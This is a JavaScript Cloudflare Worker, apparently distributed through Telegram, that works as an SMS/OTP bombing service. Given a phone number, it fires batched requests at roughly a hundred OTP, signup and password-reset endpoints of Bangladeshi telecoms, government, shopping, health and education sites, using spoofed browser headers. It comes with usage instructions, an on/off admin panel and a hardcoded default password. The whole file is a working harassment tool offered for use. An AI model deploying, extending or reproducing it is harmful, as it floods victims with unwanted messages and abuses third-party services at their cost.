const DEFAULT_ADMIN_PASSWORD = "5274100";
const KV_STATE_KEY = "otp_api_worker_state_v1";
const BATCH_SIZE = 10;
const REQUEST_TIMEOUT_MS = 2500;
const BATCH_DELAY_MS = 120;

const CREDITS = {
  Api_Owner: "@MehediSanix",
  Developer: "@XrootCodeX",
  Telegram: "@CobraX_Expire"
};

const MEMORY_STATE = {
  apiEnabled: true
};

const API_LIST = [
  ["GP WebLogin", "https://webprogramda.grameenphone.com/backend/api/v1/otp", { msisdn: "z" }],
  ["GP Call OTP", "https://webprogramda.grameenphone.com/backend/api/v1/call-otp", { msisdn: "z" }],
  ["GP Flexiplan", "https://gpwebms.grameenphone.com/api/v1/flexiplan-purchase/activation", { msisdn: "z", bundle_id: 60817 }],
  ["GP FWA", "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp", { phone: "z", email: "", language: "en" }],
  ["GP MyGP App", "https://mygp.app/api/v1/auth/request-otp", { msisdn: "z" }],
  ["GP Another", "https://mygp.app/api/v1/auth/request-otp", { msisdn: "z" }],
  ["BTCL MyBTCL", "https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json", { phoneNbr: "z", OTPType: 1 }],
  ["BTCL PhoneBill", "https://phonebill.btcl.com.bd/api/bcare/anonym/sendOTP.json", { phoneNbr: "z", OTPType: 1 }],
  ["BTCL BDIA", "https://bdia.btcl.com.bd/client/client/registrationMobVerification-2.jsp", { actionType: "otpSend", mobileNo: "z" }],
  ["Robi Login", "https://www.robi.com.bd/api/auth/otp/send", { msisdn: "z" }],
  ["Ribi OTP", "https://www.robi.com.bd/en/api/send-otp", { msisdn: "z", service: "login" }],
  ["Airtel BD", "https://api.bd.airtel.com/v1/account/login/otp", { phone_number: "e80" }],
  ["Airtel Register", "https://api.bd.airtel.com/v1/account/register/otp", { phone_number: "e80" }],
  ["Teletalk", "https://www.teletalk.com.bd/api/send-otp", { mobile: "z" }],

  ["Bioscope Plus", "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en", { number: "p80" }],
  ["Chorki", "https://api-dynamic.chorki.com/v2/auth/login?country=BD&platform=web&language=en", { number: "p80" }],
  ["Deepto Play", "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en", { number: "p80" }],
  ["MyGP Cinema", "https://api.mygp.cinematic.mobi/api/v1/send-common-otp-wap/", { msisdn: "z" }],
  ["Binge BD", "https://api.binge.com.bd/api/v1/auth/otp/send", { mobile: "e80" }],
  ["Hoichoi", "https://hoichoi.com/bd/api/login-request-otp", { mobile: "e80", country: "BD" }],
  ["Addatimes", "https://addatimes.com/api/v1/auth/login", { phone: "e80" }],
  ["iScreen BD", "https://api.iscreen.com/auth/otp", { phone: "e80" }],

  ["Rokomari", "https://www.rokomari.com/otp/send", {}],
  ["Pickaboo", "https://www.pickaboo.com/rest/default/V1/customer-check/exist", { mobile: "z" }],
  ["Amarbay", "https://backend.amarbay.com/user/find_user_by_phone/", { phone_number: "z" }],
  ["Shwapno", "https://www.shwapno.com/api/auth", { phoneNumber: "p80" }],
  ["Meena Bazar", "https://mbonlineapi.com/api/front/send/otp", { CellPhone: "z", type: "login" }],
  ["Zipper BD", "https://www.zipper.com.bd/api/v1/sms/send-otp", { phone: "e80" }],
  ["Klassy BD", "https://api.klassy.com.bd/client/v2/public/user/register/send/otp", { phone: "z" }],
  ["Offbeat BD", "https://offbeatbd.shop/my-account/register", { name: "Sanix", phone: "z", email: "sanix@gmail.com", password: "Sanix123@" }],
  ["Swap BD", "https://api.swap.com.bd/api/v1/send-otp/v2", { phone: "z" }],
  ["Othoba", "https://www.othoba.com/api/login/phone-otp", { phone: "z" }],
  ["Daraz BD", "https://gw-api.daraz.bd/rest/v2/otp/request", { mobile: "z" }],
  ["Evaly", "https://api.evaly.com/api/send-otp", { phone: "z" }],
  ["Priyoshop", "https://api.priyoshop.com/auth/otp/send", { mobile: "z" }],
  ["Bagdoom", "https://www.bagdoom.com/api/auth/onp/send", { phone: "z" }],
  ["Bikroy", "https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=", {}],
  ["Khaas Food", "https://www.khaasfood.com/api/auth/request-otp", { username: "z" }],
  ["Chardike", "https://api.chardike.com/api/chardike-login-need", { phone: "z", otp_type: "login", from_request: "web" }],
  ["Diamond World", "https://www.diamondworldltd.com/web/commonRest/generateOTP.json", { mobileNo: "z", type: "SIGNUP" }],
  ["Wafilife", "https://www.wafilife.com/api/auth/send-otp", { mobileNumber: "z" }],
  ["BD89", "https://www.bd89.biz/wps/v2/verification/sms/send", { countryDialingCode: "880", mobileNum: "c", operationType: 5 }],
  ["Ajkerdeal", "https://ajkerdeal.com/api/auth/send-otp", { phone: "z" }],
  ["Paikaree", "https://backapi.paikaree.com.bd/api/register-pin", { phone: "z", branch_id: "1" }],
  ["Amargram", "https://amargram.com/api/send-otp", { phone: "z" }],
  ["Cellbazar", "https://www.cellbazar.com/api/send-otp", { phone: "z" }],
  ["Kaymu", "https://www.kaymu.com.bd/api/send-otp", { phone: "z" }],

  ["Arogga", "https://api.arogga.com/auth/v1/sms/send/", { mobile: "z", fcmToken: "", referral: "" }],
  ["MedEasy", "https://api.medeasy.health/api/send-otp/", {}],
  ["Shohoz Health", "https://api.shohozhealth.com/auth/otp/send", { phone: "z" }],
  ["ePharma", "https://epharma.com.bd/authentication/send-otp", { number: "p8" }],
  ["Lazz Pharma", "https://www.lazzpharma.com/MessagingArea/OtpMessage/WebUpdatePassword", { ActivityId: "b484bfcb", Phone: "z" }],
  ["Renix Care", "https://renixapi.renixcare.com/sms-api/send-otp", { phone: "z" }],
  ["Care Box", "https://www.api-care-box.click/api/user/register/", { Name: "Sanix", Phone: "p80" }],
  ["The Clinicall", "https://theclinicall.com/bkapi/auth/user/otp/signin", { countryCode: "BD", dialCode: "880", phone: "c" }],
  ["Osudpotro", "https://api.osudpotro.com/api/v1/users/send_otp", { mobile: "p8", deviceToken: "web", language: "en", os: "web" }],
  ["Sailor Clothing", "https://backend.sailor.clothing/api/v2/auth/password/forget_request", { email_or_phone: "z", send_code_by: "phone" }],
  ["Skin Care Shop", "https://skincareshop.com.bd/wp-admin/admin-ajax.php", { action: "digits_forms_ajax", type: "register", phone: "z", digits_reg_name: "Sanix", dig_otp: "otp", sub_action: "sms_otp" }],

  ["Pathao", "https://foodwebapi.pathao.com/auth/get-otp", { country_prefix: "880", national_number: "10", country_id: 1, client_id: "2687095231" }],
  ["RedX", "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp", { phoneNumber: "z" }],
  ["Paperfly", "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php", { full_name: "Sanix", company_name: "Sanix", email_address: "sanix@gmail.com", phone_number: "z" }],
  ["eCourier", "https://backoffice.ecourier.com.bd/api/web/individual-send-otp", {}],
  ["Sundarban Courier", "https://sundarbancourier.com/api/v1/auth/otp", { phone: "z" }],
  ["Shombhob", "https://shombhob.com/api/otp-login", { phone: "z" }],
  ["Steadfast", "https://steadfastcourier.com/api/auth/request-otp", { phone: "z" }],
  ["Kuri er Kotha", "https://kurierkotha.com/api/login/otp", { phone: "z" }],

  ["Shikho", "https://api.shikho.com/auth/v2/send/sms", { phone: "e80", type: "student", auth_type: "signup", vendor: "shikho" }],
  ["Ghoori Learning", "https://api.ghoorilearning.com/api/auth/signup/otp", { mobile_no: "z" }],
  ["Bohubrihi", "https://bb-api.bohubrihi.com/public/activity/otp", { phone: "z", intent: "login" }],
  ["Ostad App", "https://api.ostad.app/api/v2/user/with-otp", { msisdn: "z" }],
  ["Roots Register", "https://api.rootsedulive.com/v2/auth/register", { name: "Sanix", phone: "e80", email: "sanix@gmail.com", password: "Sanix123@" }],
  ["Roots Forget", "https://api.rootsedulive.com/v2/auth/forgot-password", { phone: "e80" }],
  ["English Moja", "https://api.englishmojabbd.com/api/v1/auth/phone/check", { phone: "p80" }],
  ["iEducation", "https://www.ieducationbd.com/api/account/check_user", { mobile: "z" }],
  ["ACS School", "https://8t09wa0n0a.execute-api.ap-south-1.amazonaws.com/poc/api/v1/otp/send", { phone: "z" }],
  ["Mojaru", "https://new.mojaru.com/api/student/registration", { mobile_or_email: "z" }],
  ["10 Min School", "https://api.10minuteschool.com/api/v1/auth/otp/send", { phone: "e80" }],

  ["Fundesh", "https://fundesh.com.bd/api/auth/generateOTP?service_key=", { msisdn: "c" }],
  ["Hishabee", "https://app.hishabee.business/api/V2/otp/send", {}],
  ["AppLink", "https://apps.applink.com.bd/appstore-v4-server/login/otp/request", { msisdn: "e8" }],
  ["Garibook", "https://api.garibookadmin.com/api/v3/user/login", { mobile: "z", recaptcha_token: "x", channel: "web" }],
  ["Sheba", "https://accountkit.sheba.xyz/api/shoot-otp", { mobile: "p8", app_id: "8329815A6D1AE6DD", api_token: "z76Xn2J8Ks" }],
  ["Apex4U", "https://api.apex4u.com/api/auth/login", { phoneNumber: "z" }],
  ["Rang BD", "https://api.rang-bd.com/api/auth/otp", { phone: "z" }],
  ["Virgo BD", "https://backend.virgobd.com/api/v2/auth/signup", { country_code: "BD", phone: "z", email: "sanix@gmail.com", password: "Sanix123@" }],
  ["Choice Legacy", "https://choicelegacy.com.bd/apps/choice-legacy-prod/customer/account/send-otp", { phone: "p80", register: true }],
  ["Isho", "https://www.isho.com/register_otp", { phone: "z", email: "sanix@gmail.com" }],
  ["BD Tickets", "https://api.bdtickets.com:20100/v1/auth", { createUserCheck: true, phoneNumber: "p8", applicationChannel: "WEB_APP" }],
  ["Nexthand", "https://api.nexthand.com/api/send-otp", { check_type: "phone_number", email: "", phone_number: "z" }],
  ["Sumash Tech", "https://www.sumashtech.com/api/send-otp", { username: "z", purpose: "registration", channel: "SMS" }],
  ["Ilyn Global", "https://api.ilyn.global/auth/signup", {}],
  ["Kirei BD", "https://frontendapi.kireibd.com/api/v2/send-login-otp", { email: "z" }],
  ["Apple Gadgets", "https://storeapi.applegadgetsbd.com/api/customer/otp", { contact: "z" }],
  ["Camera Bazar", "https://api.camerabazar.net/api/auth/phone-code", { phone: "z", purpose: "register" }],
  ["PCB Store", "https://admin.pcbstore.net/api/registration", { name: "Sanix", email: "sanix@gmail.com", phone: "z", password: "Sanix123@" }],
  ["Priyoshikkhaloy", "https://app.priyoshikkhaloy.com/api/user/register-login.php", { mobile: "z" }],
  ["TimeZone BD", "https://backend.timezonebd.com/api/v1/user/otp-login", { phone: "z" }],
  ["Win2Gain", "https://api.win2gain.com/api/Users/RequestOtp", {}],
  ["PBS", "https://apialpha.pbs.com.bd/api/OTP/generateOTP", { userPhone: "z", otp: "" }],
  ["Mevrik", "https://channels.mevrik.com:4202/api/v1/claim-session", { data: { user_ref: "z", name: "Sanix" } }],
  ["Shohoz Bus", "https://api.shohoz.com/bus/api/send-otp", { phone: "z" }],
  ["Shohoz Launch", "https://api.shohoz.com/launch/api/send-otp", { phone: "z" }],
  ["Shohoz Train", "https://api.shohoz.com/train/api/send-otp", { phone: "z" }],
  ["GP Flexi Another", "https://gpwebms.grameenphone.com/api/v1/flexiplan-purchase/activation", { msisdn: "z", bundle_id: 12345 }],
  ["GP FWA 2", "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp", { phone: "z", email: "", language: "en" }]
];

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

export default {
  async fetch(request, env, ctx) {
    const urlObj = new URL(request.url);
    const pathname = urlObj.pathname;

    const corsHeaders = {
      "Access-Control-Allow-Origin": "*",
      "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type, Accept, x-admin-password"
    };

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    const jsonResponse = (data, status = 200) =>
      new Response(JSON.stringify(data, null, 2), {
        status,
        headers: {
          "Content-Type": "application/json; charset=UTF-8",
          "Cache-Control": "no-store",
          ...corsHeaders
        }
      });

    const htmlResponse = (html, status = 200) =>
      new Response(html, {
        status,
        headers: {
          "Content-Type": "text/html; charset=UTF-8",
          "Cache-Control": "no-store",
          ...corsHeaders
        }
      });

    const kv = env && env.API_KV ? env.API_KV : null;
    const adminPass = env && env.ADMIN_PASSWORD ? String(env.ADMIN_PASSWORD) : DEFAULT_ADMIN_PASSWORD;
    const state = await loadState(kv);

    if (pathname === "/admin" && request.method === "GET") {
      return htmlResponse(renderAdminHtml(state.apiEnabled, Boolean(kv)), 200);
    }

    if (pathname.startsWith("/admin/api/")) {
      const headerPass = request.headers.get("x-admin-password") || "";
      let bodyData = {};
      if (request.method === "POST") {
        try {
          bodyData = await request.json();
        } catch {
          bodyData = {};
        }
      }

      const authPass = headerPass || bodyData.password || "";
      if (!authPass || authPass !== adminPass) {
        return jsonResponse({
          status: "error",
          error: "ভুল অ্যাডমিন পাসওয়ার্ড।",
          ...CREDITS
        }, 401);
      }

      if (pathname === "/admin/api/toggle" && request.method === "POST") {
        state.apiEnabled = typeof bodyData.enabled === "boolean" ? bodyData.enabled : !state.apiEnabled;
        await saveState(kv, state);
        return jsonResponse({
          status: "success",
          apiEnabled: state.apiEnabled,
          storage: kv ? "Cloudflare KV" : "Memory",
          ...CREDITS
        }, 200);
      }

      return jsonResponse({
        status: "error",
        error: "Admin endpoint not found.",
        ...CREDITS
      }, 404);
    }

    if (!state.apiEnabled) {
      return jsonResponse({
        status: "disabled",
        message: "API সাময়িকভাবে বন্ধ রাখা হয়েছে। আপডেটের জন্য @CobraX_Empire চ্যানেলে যুক্ত থাকুন।",
        ...CREDITS
      }, 503);
    }

    let phone = urlObj.searchParams.get("phone") || urlObj.searchParams.get("number") || "";
    const detail = urlObj.searchParams.get("detail") === "1" || urlObj.searchParams.get("detail") === "true";
    const syncMode = urlObj.searchParams.get("sync") === "1" || urlObj.searchParams.get("sync") === "true";

    if (!phone && request.method === "POST") {
      const ct = (request.headers.get("content-type") || "").toLowerCase();
      try {
        if (ct.includes("application/json")) {
          const body = await request.json();
          phone = body?.phone ?? body?.number ?? "";
        } else if (ct.includes("application/x-www-form-urlencoded")) {
          const form = await request.formData();
          phone = form.get("phone") ?? form.get("number") ?? "";
        }
      } catch {
        phone = "";
      }
    }

    const digits = String(phone || "").replace(/\D+/g, "");
    if (!digits || digits.length < 10) {
      return jsonResponse({
        status: "error",
        error: "Valid phone parameter missing",
        usage: {
          BACKGROUND_GET: "/?phone=017XXXXXXXX",
          SYNC_GET: "/?phone=017XXXXXXXX&sync=1&detail=1",
          POST: 'curl -X POST / -d "phone=017XXXXXXXX"'
        },
        total_endpoints: API_LIST.length,
        batch_size: BATCH_SIZE,
        ...CREDITS
      }, 400);
    }

    const pd = formatPhone(digits);

    if (!syncMode && ctx && typeof ctx.waitUntil === "function") {
      ctx.waitUntil(processInBatches(pd, BATCH_SIZE, BATCH_DELAY_MS));
      return jsonResponse({
        status: "queued",
        mode: "background",
        target: pd.z,
        total_apis: API_LIST.length,
        batch_size: BATCH_SIZE,
        message: "ব্যাকগ্রাউন্ডে ব্যাচ অনুযায়ী রিকোয়েস্ট শুরু হয়েছে।",
        ...CREDITS
      }, 202);
    }

    const startTime = Date.now();
    const results = await processInBatches(pd, BATCH_SIZE, BATCH_DELAY_MS);
    const okCount = results.filter((r) => r.ok).length;
    const failCount = results.length - okCount;

    const responseBody = {
      status: "success",
      mode: "sync",
      target: pd.z,
      total_apis: results.length,
      success_count: okCount,
      fail_count: failCount,
      elapsed_ms: Date.now() - startTime,
      ...CREDITS
    };

    if (detail) {
      responseBody.results = results;
    }

    return jsonResponse(responseBody, 200);
  }
};

async function processInBatches(pd, batchSize, delayMs) {
  const allResults = [];
  for (let i = 0; i < API_LIST.length; i += batchSize) {
    const batch = API_LIST.slice(i, i + batchSize);
    const batchResults = await Promise.all(
      batch.map(([name, rawUrl, template]) => sendEndpoint(name, rawUrl, template, pd))
    );
    allResults.push(...batchResults);
    if (i + batchSize < API_LIST.length && delayMs > 0) {
      await sleep(delayMs);
    }
  }
  return allResults;
}

function formatPhone(rawDigits) {
  let c = String(rawDigits || "").replace(/\D+/g, "");
  if (c.startsWith("880")) {
    c = c.slice(3);
  } else if (c.startsWith("88")) {
    c = c.slice(2);
  } else if (c.startsWith("0")) {
    c = c.slice(1);
  }

  return {
    c,
    z: `0${c}`,
    e8: `88${c}`,
    e88: `88${c}`,
    e80: `880${c}`,
    e880: `880${c}`,
    p8: `+88${c}`,
    p80: `+880${c}`,
    p880: `+880${c}`,
    "10": c.length >= 10 ? c.slice(-10) : c
  };
}

function applyPlaceholders(val, pd) {
  if (typeof val === "string") {
    const out = val
      .replaceAll("z", pd.z)
      .replaceAll("c", pd.c)
      .replaceAll("e8", pd.e8)
      .replaceAll("e88", pd.e88)
      .replaceAll("e80", pd.e80)
      .replaceAll("e880", pd.e880)
      .replaceAll("p8", pd.p8)
      .replaceAll("p80", pd.p80)
      .replaceAll("p880", pd.p880)
      .replaceAll("10", pd["10"]);

    if (out.startsWith("{")) {
      try {
        return JSON.parse(out);
      } catch {
        return out;
      }
    }
    return out;
  }

  if (Array.isArray(val)) {
    return val.map((item) => applyPlaceholders(item, pd));
  }

  if (val && typeof val === "object") {
    const obj = {};
    for (const [k, v] of Object.entries(val)) {
      obj[k] = applyPlaceholders(v, pd);
    }
    return obj;
  }

  return val;
}

async function sendEndpoint(name, rawUrl, template, pd) {
  const payload = applyPlaceholders(template, pd);
  const hasBody = payload && Object.keys(payload).length > 0;
  let url = rawUrl;

  if (!hasBody && rawUrl.includes("?phone=")) {
    url = `${rawUrl}${encodeURIComponent(pd.z)}`;
  }

  const headers = {
    "User-Agent": "Mozilla/5.0 (Linux; Android 16; Pixel 10 Pro) AppleWebKit/537.36 Chrome/128.0",
    "Accept": "application/json, text/plain, */*",
    "Content-Type": "application/json",
    "Accept-Language": "en-US,en;q=0.9,bn;q=0.8",
    "Accept-Encoding": "gzip, deflate",
    "Connection": "keep-alive",
    "x-requested-with": "mark.via.gp",
    "Origin": "https://www.google.com",
    "Referer": "https://www.google.com/"
  };

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), REQUEST_TIMEOUT_MS);

  try {
    const res = await fetch(url, {
      method: hasBody ? "POST" : "GET",
      signal: controller.signal,
      headers,
      body: hasBody ? JSON.stringify(payload) : undefined
    });

    const ok = [200, 201, 202, 204, 302].includes(res.status);
    return { name, ok, status: res.status };
  } catch (err) {
    return {
      name,
      ok: false,
      status: 0,
      error: err && err.message ? err.message : "Request failed"
    };
  } finally {
    clearTimeout(timer);
  }
}

async function loadState(kv) {
  if (kv) {
    try {
      const saved = await kv.get(KV_STATE_KEY, { type: "json" });
      if (saved && typeof saved === "object" && typeof saved.apiEnabled === "boolean") {
        return { apiEnabled: saved.apiEnabled };
      }
    } catch {}
  }
  return { ...MEMORY_STATE };
}

async function saveState(kv, state) {
  MEMORY_STATE.apiEnabled = Boolean(state.apiEnabled);
  if (kv) {
    try {
      await kv.put(KV_STATE_KEY, JSON.stringify(MEMORY_STATE));
    } catch {}
  }
}

function renderAdminHtml(enabled, hasKv) {
  return `<!DOCTYPE html>
<html lang="bn">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Admin • ${CREDITS.Telegram}</title>
  <style>
    body { font-family: sans-serif; background: #0b0f17; color: #f1f5f9; padding: 24px; }
    .box { max-width: 420px; margin: 0 auto; background: #131b2b; padding: 20px; border-radius: 14px; border: 1px solid #24324d; }
    input, button { width: 100%; padding: 11px; margin-top: 10px; border-radius: 8px; border: none; font-size: 14px; }
    input { background: #0b0f17; color: #fff; border: 1px solid #334155; }
    button { background: #22c55e; color: #052e16; font-weight: 700; cursor: pointer; }
    .off { background: #ef4444; color: #fff; }
    .meta { font-size: 12px; color: #94a3b8; margin-top: 12px; }
  </style>
</head>
<body>
  <div class="box">
    <h3>API Control (${CREDITS.Telegram})</h3>
    <p class="meta">Owner: ${CREDITS.Api_Owner} | Dev: ${CREDITS.Developer} | Storage: ${hasKv ? "Cloudflare KV" : "Memory"}</p>
    <p>Status: <strong id="st">${enabled ? "ONLINE" : "OFFLINE"}</strong></p>
    <input type="password" id="pw" placeholder="Admin Password" />
    <button id="btn" class="${enabled ? "off" : ""}" onclick="toggle()">${enabled ? "Turn OFF API" : "Turn ON API"}</button>
    <div id="msg" class="meta"></div>
  </div>
  <script>
    async function toggle() {
      const password = document.getElementById("pw").value.trim();
      const res = await fetch("/admin/api/toggle", {
        method: "POST",
        headers: { "Content-Type": "application/json", "x-admin-password": password },
        body: JSON.stringify({ password })
      });
      const data = await res.json();
      if (!res.ok) return alert(data.message || "Failed");
      const on = Boolean(data.apiEnabled);
      document.getElementById("st").textContent = on ? "ONLINE" : "OFFLINE";
      const btn = document.getElementById("btn");
      btn.textContent = on ? "Turn OFF API" : "Turn ON API";
      btn.className = on ? "off" : "";
      document.getElementById("msg").textContent = "Saved to " + data.storage;
    }
  </script>
</body>
</html>`;
}
